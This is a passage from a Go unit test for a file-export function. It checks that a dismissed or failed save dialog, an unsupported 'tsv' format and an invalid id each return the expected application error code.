		t.Errorf("a dismissed dialog = %q, %v, offered %q", path, err, saver.name)
	}
	if _, err := export(&fakeSaver{err: errors.New("no dialog")}, id, "csv"); codeOf(t, err) != apperr.CodeInternal {
		t.Errorf("a failed dialog = %v", err)
	}
	if _, err := export(&fakeSaver{path: "/x"}, id, "tsv"); codeOf(t, err) != apperr.CodeValidation {
		t.Errorf("tsv = %v, want VALIDATION", err)
	}
	if _, err := export(&fakeSaver{path: "/x"}, "nope", "csv"); codeOf(t, err) != apperr.CodeValidation {
		t.Errorf("a bad id = %v, want VALIDATION", err)
	}
}
